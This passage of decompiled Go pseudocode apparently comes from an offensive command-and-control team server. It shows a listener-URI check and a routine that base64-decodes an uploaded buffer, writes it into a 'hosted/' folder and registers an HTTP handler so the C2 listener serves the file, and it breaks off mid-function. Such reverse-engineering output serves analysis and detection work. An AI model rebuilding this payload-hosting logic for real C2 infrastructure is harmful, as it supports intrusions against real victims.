  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
  {
    v12 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v12;
  }
  v10 = a1;
  v13 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a1, "listener_uri", 12);
  if ( v13._1 == 0 )
    return 0;
  if ( *(_QWORD *)v13._0 == 0 )
    return 0;
  v2 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "listener_uri", 12);
  if ( (RTYPE *)*v2 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v2, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v14 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v2[1], "listener_name", 13);
  if ( v14._1 == 0 )
    return 0;
  if ( *(_QWORD *)v14._0 == 0 )
    return 0;
  v3 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "listener_uri", 12);
  if ( (RTYPE *)*v3 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v3, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v15 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v3[1], &unk_84C153, 3);
  if ( v15._1 == 0 )
    return 0;
  if ( *(_QWORD *)v15._0 == 0 )
    return 0;
  v4 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "listener_uri", 12);
  if ( (RTYPE *)*v4 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v4, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v16 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v4[1], "mime_type", 9);
  if ( v16._1 == 0 )
    return 0;
  if ( *(_QWORD *)v16._0 == 0 )
    return 0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v5 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v10, "listener_uri", 12);
  if ( (RTYPE *)*v5 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v5, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v6 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v5[1], "listener_name", 13);
  if ( *(RTYPE **)v6 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v6, &RTYPE_string, &`RTYPE_interface {}`);
  if ( runtime.mapaccess2_faststr(
         &`RTYPE_map[string]interface {}`,
         qword_B59100,
         **(_QWORD **)(v6 + 8),
         *(_QWORD *)(*(_QWORD *)(v6 + 8) + 8LL))._1 != 0 )
  {
    v7 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v7 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v7);
    return 1;
  }
  else
  {
    v9 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v9 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v9);
    return 0;
  }
}


/* ---- main.br_addlisteneruri  @ ./brute_listener_api.go:2916  ---- */
// main.br_addlisteneruri
__int64 __golang main.br_addlisteneruri(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  _QWORD *v13; // rax
  _QWORD *v14; // rax
  void **v15; // rdx
  _QWORD *v16; // rax
  _QWORD *v17; // rax
  __int64 v18; // rdx
  _QWORD *v19; // rax
  _QWORD *v20; // rax
  void **v21; // rdx
  _QWORD *v22; // rax
  unsigned __int32 v23; // edx
  _QWORD *v24; // rax
  _QWORD *v25; // rax
  __int64 *v26; // rdx
  _QWORD *v27; // rax
  _QWORD *v28; // rax
  __int64 *v29; // rdx
  _QWORD *v30; // rax
  __int64 v31; // rax
  char v32; // dl
  unsigned __int32 v33; // r12d
  bool v34; // zf
  _QWORD *v35; // rax
  _QWORD *v36; // rax
  __int64 *v37; // rdx
  __int64 v38; // r10
  __int64 v39; // rdx
  __int64 v40; // r9
  __int64 i; // rax
  __int64 v43; // r11
  __int64 v44; // rax
  __int64 v45; // rbx
  __int64 v46; // rbx
  _BYTE *v47; // r8
  _QWORD *v48; // rax
  char v49; // bl
  __int64 v50; // rbx
  _QWORD *v51; // rax
  _QWORD *v52; // rax
  RTYPE *v53; // rsi
  __int64 v54; // rdx
  __int64 v55; // rcx
  __int64 v56; // rsi
  __int64 v57; // rax
  __int64 v58; // rbx
  __int64 v59; // rax
  uint8 *v60; // rcx
  void **v61; // r11
  __int64 v62; // rbx
  void **v63; // rax
  void *v64; // rdx
  void **v65; // r11
  __int64 v66; // rax
  void **v67; // rax
  void *v68; // rcx
  void **v69; // r11
  main.c2_arghandler *v70; // rcx
  void **v71; // r11
  uint8 *v72; // rdx
  void **v73; // r11
  main.c2_arghandler *v74; // rdx
  void **v75; // r11
  __int64 v76; // rbx
  _QWORD *v77; // rax
  void *v78; // rdx
  _QWORD *v79; // rax
  void *v80; // rcx
  _QWORD *v81; // rax
  __int64 v82; // rcx
  void **v83; // r11
  __int64 v84; // rax
  __int64 v85; // rax
  __int64 v86; // rax
  uint8 *v87; // rcx
  void **v88; // r11
  __int64 v89; // rax
  __int64 v90; // rax
  __int64 v91; // rdi
  uint8 *v92; // rcx
  void **v93; // r11
  __int64 v94; // rbx
  __int64 v95; // rax
  __int64 v96; // rax
  __int64 v97; // rbx
  uint8 *v98; // rcx
  void **v99; // r11
  __int64 v100; // rbx
  __int64 v101; // rbx
  __int64 v102; // rbx
  char v103; // bl
  __int64 v104; // rax
  __int64 v105; // rbx
  __int64 v106; // rax
  __int64 v107; // rbx
  char v108; // [rsp+0h] [rbp-184h]
  char v109; // [rsp+1h] [rbp-183h]
  char v110; // [rsp+1h] [rbp-183h]
  char v111; // [rsp+2h] [rbp-182h]
  __int64 v112; // [rsp+4h] [rbp-180h]
  __int64 v113; // [rsp+Ch] [rbp-178h]
  __int64 v114; // [rsp+14h] [rbp-170h]
  void *v115; // [rsp+1Ch] [rbp-168h]
  __int64 v116; // [rsp+24h] [rbp-160h]
  __int64 v117; // [rsp+2Ch] [rbp-158h]
  __int64 v118; // [rsp+34h] [rbp-150h] BYREF
  __int64 v119; // [rsp+3Ch] [rbp-148h]
  RTYPE *v120; // [rsp+44h] [rbp-140h]
  __int64 v121; // [rsp+4Ch] [rbp-138h]
  __int64 v122; // [rsp+54h] [rbp-130h]
  __int64 v123; // [rsp+5Ch] [rbp-128h]
  __int64 v124; // [rsp+64h] [rbp-120h]
  __int64 v125; // [rsp+6Ch] [rbp-118h]
  _BYTE *v126; // [rsp+74h] [rbp-110h]
  main.c2_arghandler *p_main.c2_arghandler; // [rsp+7Ch] [rbp-108h]
  __int64 v128; // [rsp+84h] [rbp-100h]
  __int64 v129; // [rsp+8Ch] [rbp-F8h]
  __int64 v130; // [rsp+94h] [rbp-F0h]
  void *v131; // [rsp+9Ch] [rbp-E8h]
  __int64 v132; // [rsp+A4h] [rbp-E0h]
  uint8 *v133; // [rsp+ACh] [rbp-D8h]
  __int64 v134; // [rsp+B4h] [rbp-D0h]
  __int64 v135; // [rsp+BCh] [rbp-C8h]
  _QWORD *v136; // [rsp+C4h] [rbp-C0h]
  `*os.File` v137; // [rsp+CCh] [rbp-B8h]
  __int64 v138; // [rsp+D4h] [rbp-B0h]
  __int64 v139; // [rsp+DCh] [rbp-A8h]
  uint8 *v140; // [rsp+E4h] [rbp-A0h]
  __int64 v141; // [rsp+ECh] [rbp-98h]
  __int64 v142; // [rsp+F4h] [rbp-90h]
  __int64 v143; // [rsp+FCh] [rbp-88h]
  __int128 v144; // [rsp+104h] [rbp-80h] BYREF
  _QWORD v145[2]; // [rsp+114h] [rbp-70h] BYREF
  __int128 v146; // [rsp+124h] [rbp-60h] BYREF
  __int128 v147; // [rsp+134h] [rbp-50h]
  __int128 v148; // [rsp+144h] [rbp-40h] BYREF
  __int128 v149; // [rsp+154h] [rbp-30h]
  __int128 v150; // [rsp+164h] [rbp-20h]
  __int64 (__golang **v151)(__int64); // [rsp+174h] [rbp-10h]
  __int64 v152; // [rsp+18Ch] [rbp+8h]
  __int64 v153; // [rsp+194h] [rbp+10h]
  __int64 v154; // [rsp+194h] [rbp+10h]
  __int64 v155; // [rsp+19Ch] [rbp+18h]
  __int64 v156; // [rsp+19Ch] [rbp+18h]
  __int64 v157; // [rsp+1A4h] [rbp+20h]
  __int64 v158; // [rsp+1ACh] [rbp+28h]
  `struct { F uintptr; .autotmp_81 string }` *`p_struct { F uintptr; .autotmp_81 string }`; // 0:rax.8
  $40093F27315F398F610BEC6400DBDA41 *v160; // 0:rax.8
  `struct { F uintptr; .autotmp_84 string }` *`p_struct { F uintptr; .autotmp_84 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_83 string }` *`p_struct { F uintptr; .autotmp_83 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_80 string }` *`p_struct { F uintptr; .autotmp_80 string }`; // 0:rax.8
  _2__QWORDs v164; // 0:kr10_16.16
  _2__QWORDs v165; // 0:kr20_16.16
  _2__QWORDs v166; // 0:kr30_16.16
  _2__QWORDs v167; // 0:kr40_16.16
  __QWORD__BYTE v168; // 0:kr90_16.16
  _2__QWORDs v169; // 0:krA0_16.16
  _2__QWORDs v170; // 0:krB0_16.16
  _2__QWORDs v171; // 0:krE0_16.16
  _2__QWORDs v172; // 0:krF0_16.16
  _2__QWORDs v173; // 0:kr140_16.16
  _2__QWORDs v174; // 0:kr150_16.16
  _2__QWORDs v175; // 0:kr160_16.16
  _2__QWORDs v176; // 0:kr170_16.16
  _3__QWORDs v177; // 0:krC0_24.24
  _4__QWORDs v178; // 0:kr100_32.32

  while ( (unsigned __int64)&v118 <= *(_QWORD *)(v5 + 16) )
  {
    v152 = a1;
    v154 = a2;
    v156 = a3;
    v157 = a4;
    v158 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v152;
    a2 = v154;
    a3 = v156;
    a4 = v157;
    a5 = v158;
  }
  v151 = nullptr;
  v155 = a3;
  v153 = a2;
  v143 = a4;
  v142 = a5;
  v124 = a1;
  v125 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v141 = runtime.convT64(v124);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v141;
    *v12 = (void *)v141;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v141;
  }
  v10[1] = v11;
  if ( (unsigned __int8)main.verify_listener_uri(v142) == 0 )
    return main.write_websocket(v143, v125);
  v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
  if ( (RTYPE *)*v13 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v13, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v13[1], "listener_name", 13);
  if ( (RTYPE *)*v14 != &RTYPE_string )
    runtime.panicdottypeE(*v14, &RTYPE_string, &`RTYPE_interface {}`);
  v15 = (void **)v14[1];
  v133 = (uint8 *)*v15;
  v117 = (__int64)v15[1];
  v16 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
  if ( (RTYPE *)*v16 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v16, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v17 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v16[1], &unk_84C153, 3);
  if ( (RTYPE *)*v17 != &RTYPE_string )
    runtime.panicdottypeE(*v17, &RTYPE_string, &`RTYPE_interface {}`);
  v18 = v17[1];
  v112 = *(_QWORD *)(v18 + 8);
  v126 = *(_BYTE **)v18;
  v19 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
  if ( (RTYPE *)*v19 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v19, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v20 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v19[1], "mime_type", 9);
  if ( (RTYPE *)*v20 != &RTYPE_string )
    runtime.panicdottypeE(*v20, &RTYPE_string, &`RTYPE_interface {}`);
  v21 = (void **)v20[1];
  v131 = *v21;
  v115 = v21[1];
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v22 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v133, v117);
  if ( (RTYPE *)*v22 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v22, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v103 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v22[1], "dnshost-lntdll", 7)._1;
  v23 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v23 != 0 )
  {
    v108 = v103;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v23);
    v103 = v108;
  }
  if ( v103 != 0 )
  {
    runtime.newproc(off_895610);
    return main.write_websocket(v143, v125);
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v24 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v133, v117);
  if ( (RTYPE *)*v24 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v24, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v25 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v24[1], "host", 4);
  if ( (RTYPE *)*v25 != &RTYPE_string )
    runtime.panicdottypeE(*v25, &RTYPE_string, &`RTYPE_interface {}`);
  v26 = (__int64 *)v25[1];
  v129 = *v26;
  v114 = v26[1];
  v27 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v133, v117);
  if ( (RTYPE *)*v27 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v27, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v28 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v27[1], "port", 4);
  if ( (RTYPE *)*v28 != &RTYPE_string )
    runtime.panicdottypeE(*v28, &RTYPE_string, &`RTYPE_interface {}`);
  v29 = (__int64 *)v28[1];
  v128 = *v29;
  v113 = v29[1];
  v30 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v133, v117);
  if ( (RTYPE *)*v30 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v30, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v31 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v30[1], &unk_84C0FF, 3);
  if ( *(RTYPE **)v31 != &RTYPE_bool )
    runtime.panicdottypeE(*(_QWORD *)v31, &RTYPE_bool, &`RTYPE_interface {}`);
  v32 = **(_BYTE **)(v31 + 8);
  v33 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v33 != 0 )
  {
    v111 = v32;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v33);
    v34 = v111 == 0;
  }
  else
  {
    v34 = v32 == 0;
  }
  if ( v34 )
  {
    v165 = runtime.concatstring4(0, "http://", 7, v129, v114, &unk_90EFD8, 1, v128, v113);
    v104 = v165._0;
    v105 = v165._1;
  }
  else
  {
    v164 = runtime.concatstring4(0, "https://", 8, v129, v114, &unk_90EFD8, 1, v128, v113);
    v104 = v164._0;
    v105 = v164._1;
  }
  v118 = v105;
  v134 = v104;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v35 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v133, v117);
  if ( (RTYPE *)*v35 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v35, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v36 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v35[1], "c2_uri", 6);
  if ( (RTYPE *)*v36 != &`RTYPE_[]string` )
    runtime.panicdottypeE(*v36, &`RTYPE_[]string`, &`RTYPE_interface {}`);
  v37 = (__int64 *)v36[1];
  v38 = *v37;
  v139 = *v37;
  v39 = v37[1];
  v122 = v39;
  v40 = v112;
  for ( i = 0; i < v39; i = v43 + 1 )
  {
    v43 = i;
    v44 = 16 * i;
    v45 = *(_QWORD *)(v44 + v38);
    if ( *(_QWORD *)(v38 + v44 + 8) == v40 )
    {
      v123 = v43;
      if ( (unsigned __int8)runtime.memequal(v126, v45, v40) != 0 )
      {
        v46 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v46 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v46);
        return main.write_websocket(v143, v125);
      }
      v39 = v122;
      v40 = v112;
      v38 = v139;
      v43 = v123;
    }
  }
  if ( v40 != 0 )
  {
    v47 = v126;
    if ( *v126 == 47 )
    {
      v166 = runtime.concatstring2(0, v133, v117, v126, v40);
      v106 = v166._0;
      v107 = v166._1;
      goto LABEL_56;
    }
  }
  else
  {
    v47 = v126;
  }
  v167 = runtime.concatstring3(0, v133, v117, L"/", 1, v47, v40);
  v106 = v167._0;
  v107 = v167._1;
LABEL_56:
  v116 = v107;
  v132 = v106;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B591B0, v106, v107)._1 != 0 )
  {
    v48 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
    if ( (RTYPE *)*v48 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*v48, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v48[1], "buffer", 6)._1 == 0 )
    {
      v50 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v50 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v50);
      return main.write_websocket(v143, v125);
    }
    v49 = 1;
  }
  else
  {
    v49 = runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B591B8, v132, v116)._1;
    if ( v49 != 0 )
    {
      v109 = v49;
      v51 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
      if ( (RTYPE *)*v51 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*v51, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v51[1], "buffer", 6)._1 == 0 )
      {
        v102 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v102 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v102);
        return main.write_websocket(v143, v125);
      }
      v49 = v109;
    }
  }
  v110 = v49;
  v52 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v142, "listener_uri", 12);
  if ( (RTYPE *)*v52 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v52, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v168 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v52[1], "buffer", 6);
  v53 = *(RTYPE **)v168._0;
  if ( v168._1 == 0 )
  {
    runtime.newproc(&off_895618);
    v101 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v101 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v101);
    return main.write_websocket(v143, v125);
  }
  v136 = *(_QWORD **)(v168._0 + 8LL);
  v120 = v53;
  v169 = runtime.concatstring2(0, L"/", 1, v126, v112);
  v126 = (_BYTE *)v169._0;
  v177 = strings.genSplit(v169._0, v169._1, L"/", 1, 0, -1);
  v54 = v177._1 - 1LL;
  if ( v177._1 == 0 )
    runtime.panicIndex(v54, 0, 0);
  v170 = runtime.concatstring2(0, "hosted/", 7, *(_QWORD *)(16 * v54 + v177._0), *(_QWORD *)(v177._0 + 16 * v54 + 8));
  v135 = v170._0;
  v119 = v170._1;
  v171 = os.OpenFile(v170._0, v170._1, 66, 511);
  if ( v171._1 != 0 )
  {
    v138 = v55;
    v121 = v171._1;
    v146 = 0;
    v147 = 0;
    v96 = runtime.convTstring(v135, v119);
    *(_QWORD *)&v146 = &RTYPE_string;
    *((_QWORD *)&v146 + 1) = v96;
    if ( v121 != 0 )
      v97 = *(_QWORD *)(v121 + 8);
    else
      v97 = 0;
    *(_QWORD *)&v147 = v97;
    *((_QWORD *)&v147 + 1) = v138;
    v176 = fmt.Sprintf("Error writing file %s: %v", 25, &v146, 2, 2);
    v124 = v176._1;
    v140 = (uint8 *)v176._0;
    `p_struct { F uintptr; .autotmp_80 string }` = (`struct { F uintptr; .autotmp_80 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_80 string }`);
    `p_struct { F uintptr; .autotmp_80 string }`->.F = (uintptr)main.br_addlisteneruri.func2;
    `p_struct { F uintptr; .autotmp_80 string }`->.autotmp_80.len = v124;
    if ( dword_B89DB0 != 0 )
    {
      v99 = runtime.gcWriteBarrier1();
      v98 = v140;
      *v99 = v140;
    }
    else
    {
      v98 = v140;
    }
    `p_struct { F uintptr; .autotmp_80 string }`->.autotmp_80.str = v98;
    runtime.newproc(`p_struct { F uintptr; .autotmp_80 string }`);
    v100 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v100 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v100);
    return main.write_websocket(v143, v125);
  }
  if ( v120 != &RTYPE_string )
    runtime.panicdottypeE(v120, &RTYPE_string, &`RTYPE_interface {}`);
  v137 = (`*os.File`)v171._0;
  v178 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, *v136, v136[1]);
  if ( v178._3 != 0 )
  {
    v57 = *v136;
    v58 = v136[1];
    v144 = 0;
    v59 = runtime.convTstring(v57, v58);
    *(_QWORD *)&v144 = &RTYPE_string;
    *((_QWORD *)&v144 + 1) = v59;
    v172 = fmt.Sprintf("Error parsing response: %s", 26, &v144, 1, 1);
    v124 = v172._1;
    v140 = (uint8 *)v172._0;
    `p_struct { F uintptr; .autotmp_81 string }` = (`struct { F uintptr; .autotmp_81 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_81 string }`);
    `p_struct { F uintptr; .autotmp_81 string }`->.F = (uintptr)main.br_addlisteneruri.func3;
    `p_struct { F uintptr; .autotmp_81 string }`->.autotmp_81.len = v124;
    if ( dword_B89DB0 != 0 )
    {
      v61 = runtime.gcWriteBarrier1();
      v60 = v140;
      *v61 = v140;
    }
    else
    {
      v60 = v140;
    }
    `p_struct { F uintptr; .autotmp_81 string }`->.autotmp_81.str = v60;
    runtime.newproc(`p_struct { F uintptr; .autotmp_81 string }`);
    v62 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v62 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v62);
    return main.write_websocket(v143, v125);
  }
  v138 = v56;
  v121 = 0;
  v145[0] = main.br_addlisteneruri.func4;
  v145[1] = v137;
  v151 = (__int64 (__golang **)(__int64))v145;
  if ( `os.(*File).Write`(v137, *(`[]uint8` *)&v178._0)._1.tab != nullptr )
  {
    v146 = 0;
    v147 = 0;
    v90 = runtime.convTstring(v135, v119);
    *(_QWORD *)&v146 = &RTYPE_string;
    *((_QWORD *)&v146 + 1) = v90;
    if ( v121 != 0 )
      v91 = *(_QWORD *)(v121 + 8);
    else
      v91 = 0;
    *(_QWORD *)&v147 = v91;
    *((_QWORD *)&v147 + 1) = v138;
    v175 = fmt.Sprintf("Error writing file %s: %v", 25, &v146, 2, 2);
    v124 = v175._1;
    v140 = (uint8 *)v175._0;
    `p_struct { F uintptr; .autotmp_83 string }` = (`struct { F uintptr; .autotmp_83 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_83 string }`);
    `p_struct { F uintptr; .autotmp_83 string }`->.F = (uintptr)main.br_addlisteneruri.func5;
    `p_struct { F uintptr; .autotmp_83 string }`->.autotmp_83.len = v124;
    if ( dword_B89DB0 != 0 )
    {
      v93 = runtime.gcWriteBarrier1();
      v92 = v140;
      *v93 = v140;
    }
    else
    {
      v92 = v140;
    }
    `p_struct { F uintptr; .autotmp_83 string }`->.autotmp_83.str = v92;
    runtime.newproc(`p_struct { F uintptr; .autotmp_83 string }`);
    v94 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v94 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v94);
    v95 = main.write_websocket(v143, v125);
    return (*v151)(v95);
  }
  else
  {
    if ( v110 != 0 )
    {
      v63 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]string`, qword_B591B0, v132, v116);
      v63[1] = v115;
      if ( dword_B89DB0 != 0 )
      {
        v65 = runtime.gcWriteBarrier2();
        v64 = v131;
        *v65 = v131;
        v65[1] = *v63;
      }
      else
      {
        v64 = v131;
      }
      *v63 = v64;
      v66 = runtime.mapdelete_faststr(&`RTYPE_map[string]string`, qword_B591B8, v132, v116);
    }
    else
    {
      v67 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]string`, qword_B591B0, v132, v116);
      v67[1] = v115;
      if ( dword_B89DB0 != 0 )
      {
        v69 = runtime.gcWriteBarrier2();
        v68 = v131;
        *v69 = v131;
        v69[1] = *v67;
      }
      else
      {
        v68 = v131;
      }
      *v67 = v68;
      p_main.c2_arghandler = (main.c2_arghandler *)runtime.newobject(&RTYPE_main.c2_arghandler);
      v173 = runtime.concatstring4(0, "http://", 7, v129, v114, &unk_90EFD8, 1, v128, v113);
      v70 = p_main.c2_arghandler;
      p_main.c2_arghandler->this_c2.len = v173._1;
      if ( dword_B89DB0 != 0 )
      {
        v71 = runtime.gcWriteBarrier2();
        *v71 = (void *)v173._0;
        v71[1] = v70->this_c2.str;
      }
      v70->this_c2.str = (uint8 *)v173._0;
      v70->this_c2_id.len = v117;
      if ( dword_B89DB0 != 0 )
      {
        v73 = runtime.gcWriteBarrier2();
        v72 = v133;
        *v73 = v133;
        v73[1] = v70->this_c2_id.str;
      }
      else
      {
        v72 = v133;
      }
      v70->this_c2_id.str = v72;
      v130 = *(_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]*net/http.ServeMux`, qword_B59098, v72, v117);
      v160 = ($40093F27315F398F610BEC6400DBDA41 *)runtime.newobject(&RTYPE_$40093F27315F398F610BEC6400DBDA41);
      v160->F = (uintptr)`main.(*c2_arghandler).serve_hosted_file-fm`;
      if ( dword_B89DB0 != 0 )
      {
        v75 = runtime.gcWriteBarrier1();
        v74 = p_main.c2_arghandler;
        *v75 = p_main.c2_arghandler;
      }
      else
      {
        v74 = p_main.c2_arghandler;
      }
      v160->R = v74;
      if ( v160 == nullptr )
        runtime.gopanic(&RTYPE_string, &sHttpNilHandler);
      v66 = `net/http.(*ServeMux).Handle`(v130, v126, v169._1, `go.itab.*http.HandlerFunc,*http.Handler`, v160);
    }
    v76 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v76 != 0 )
      v66 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v76);
    v125 = runtime.makemap_small(v66);
    v77 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "access", 6);
    *v77 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v78 = (void *)v77[1];
      *runtime.gcWriteBarrier1() = v78;
    }
    v77[1] = &unk_B2D6C8;
    v79 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "status", 6);
    *v79 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
